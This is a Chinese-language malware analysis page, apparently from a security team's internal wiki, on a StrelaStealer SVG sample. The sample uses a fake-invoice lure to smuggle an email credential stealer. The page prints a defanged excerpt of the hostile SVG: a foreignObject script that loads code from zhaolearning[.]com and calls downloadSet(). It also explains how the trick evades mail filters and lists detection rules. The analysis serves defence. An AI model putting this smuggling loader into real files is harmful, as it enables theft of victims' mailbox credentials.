---
type: sample-analysis
title: "Web 2025-07 StrelaStealer 矢量图走私 VRE581245_2.svg（SVG <foreignObject> 嵌套 XHTML + 远程加载 zhaolearning[.]com/?u=script + downloadSet() 实样）"
track: "密码框诱导"
platform: "Web"
family: "StrelaStealer-ForeignObject-SVG"
sha256: "25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484"
sample_date: "2025-07-03"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/25f589f33d496b5c/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip"
parent_page: "[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马.md"
attack_surface: ["Web-SVG-ForeignObject-Smuggling", "Email-Credential-Stealer"]
coercion_mechanisms: ["european-invoice-svg-document-preview-lure"]
evasion_techniques: ["svg-foreignobject-xhtml-script-execution", "external-script-decoupled-payload-fetch"]
solvable_layers: ["SG", "page-tagger", "HSDR", "3B-Agent"]
---

# Web 2025-07 StrelaStealer 矢量图走私 VRE581245_2.svg（SVG <foreignObject> 嵌套 XHTML + 远程加载 zhaolearning[.]com/?u=script + downloadSet() 实样）

> 归属主线：`密码框诱导` | 平台：`Web` | 家族：`StrelaStealer-ForeignObject-SVG` | 关联事件页：[[[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484` |
| **归档 SHA-256（MalwareBazaar）** | `25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484` |
| **原始样本名 / 格式 / 体积** | `VRE581245_2.svg` / `svg` / `15,525` bytes |
| **捕获时间 / 家族标签** | `2025-07-03` / `StrelaStealer` |
| **本地解压样本路径（永久留存）** | [25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/25f589f33d496b5c/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg) |
| **本地原始加密归档（永久留存）** | [25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-07-03 捕获的欧洲主力邮箱凭据窃密器 **`StrelaStealer`（专攻 Outlook 与 Thunderbird 账号密码）** `.svg` 矢量图走私样本 **`VRE581245_2.svg`**（15.5 KB）。样本利用 `.svg` 附件默认由浏览器打开并允许在 `<foreignObject>` 标签内嵌完整 XHTML 与 `<script>` 的特性，外链拉取远程脚本 **`hxxps://zhaolearning[.]com/?u=script`** 并在加载后调用 `downloadSet()` 动态渲染高仿发票预览页或触发二阶段 ZIP/DLL 走私下载，绕过仅检查 HTML 附件的邮件安全策略。

### 实测字节级取证证据
- SVG `<foreignObject>` 远程脚本铁证：`<svg ...><foreignObject class='node' ...><body xmlns='hxxp://www[.]w3[.]org/1999/xhtml'><script src='hxxps://zhaolearning[.]com/?u=script'></script>...downloadSet();`（15,525 字节）。

## 3. 端到端诱骗与执行链条

以发票编号命名发送 `VRE581245_2.svg` 绕过传统邮件附件封禁 -> 受害者双击由默认浏览器打开 -> `<foreignObject>` 执行外链脚本触发 `downloadSet()` 落地 `StrelaStealer` 窃取企业邮箱密码。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, page-tagger, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 与 `page-tagger` 对邮件/下载来源 `.svg` 含 `<foreignObject>` + `<script src='http...'>` 直接 100% 静态判黑；`HSDR` 阻断由本地 `.svg` 触发下载的加密压缩包继续派生 `rundll32`/`regsvr32`。
